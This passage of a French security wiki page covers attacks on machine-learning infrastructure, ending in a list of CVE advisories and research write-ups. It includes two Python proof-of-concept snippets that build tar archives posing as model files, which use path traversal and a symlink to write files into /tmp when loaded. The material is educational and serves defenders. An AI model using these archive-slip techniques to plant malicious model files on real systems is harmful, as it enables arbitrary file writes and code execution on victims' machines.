
### <span class="translation-source-anchor" id="serveurs-de-modèles-exposés-et-infrastructure-ml"></span><span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Serveurs de modèles et infrastructure ML exposés

Le chargement d’un modèle malveillant n’est pas le seul moyen d’exécuter du code sur une infrastructure ML. Les API de soumission de tâches, les points de terminaison de validation du code et les récupérations depuis un registre de modèles de services d’IA auto-hébergés peuvent permettre d’exécuter du code sans aucun fichier de modèle. Voir [Services d’IA auto-hébergés exposés](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="traversée-de-chemin-via-les-modèles"></span><span class="translation-source-anchor" id="models-to-path-traversal"></span>Des modèles à la traversée de chemins

Comme indiqué dans [**cet article de blog**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), la plupart des formats de modèles utilisés par les différents frameworks d’IA reposent sur des archives, généralement `.zip`. Il pourrait donc être possible d’exploiter ces formats pour mener des attaques par traversée de chemins et lire des fichiers arbitraires sur le système où le modèle est chargé.<sup>[[16]](#references)</sup>

Par exemple, le code suivant permet de créer un modèle qui créera un fichier dans le répertoire `/tmp` lors de son chargement:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Ou, avec le code suivant, vous pouvez créer un modèle qui créera un lien symbolique vers le répertoire `/tmp` lors de son chargement :

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="plongée-approfondie--désérialisation-keras-keras-et-gadget-hunting"></span><span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Analyse approfondie : désérialisation des fichiers .keras et recherche de gadgets

Pour un guide ciblé sur le fonctionnement interne des fichiers .keras, l’exécution de code à distance via les couches Lambda, le problème d’importation arbitraire dans les versions ≤ 3.8 et la découverte de gadgets dans l’allowlist après le correctif, consultez :


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Blog d’OffSec – « CVE-2024-12029 – Désérialisation de données non fiables dans InvokeAI »](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [Commit 756008d du correctif d’InvokeAI](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Documentation du module Metasploit de Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – considérations de sécurité pour torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [Blog de ZDI – CVE-2025-23298 : obtenir une exécution de code à distance dans NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [Avis de ZDI : ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Commit b7eaea5 du correctif de Transformers4Rec (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Chargeur vulnérable avant correctif (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [Preuve de concept d’un checkpoint malveillant (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Chargeur après correctif (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Hugging Face Transformers](https://github.com/huggingface/transformers)
- [12] [Unit 42 – Exécution de code à distance avec les formats et bibliothèques modernes d’IA/ML](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Documentation de Hydra sur instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Commit de la liste de blocage de Hydra (avertissement concernant l’exécution de code à distance)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – De la SQLi à l’exécution de code à distance : exploitation du Checkpointer de LangGraph](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Exploiter les failles Archive Slip pour obtenir des primes élevées dans l’IA/ML](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Avis de Snyk et preuve de concept PyFunc – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [Code source de MLflow – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [API REST de MLflow – points de terminaison de téléchargement et d’envoi d’artefacts](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB : SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Taxonomie de Binarly sur l’évasion des scanners statiques de MLTracer](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – Détection de modèles malveillants avec MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [Implémentation de PyTorch pour le stockage `_load_from_bytes`](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [Table de correspondance de compatibilité de pickle dans CPython `find_class`](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [Table de correspondance des importations de CPython `_compat_pickle`](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
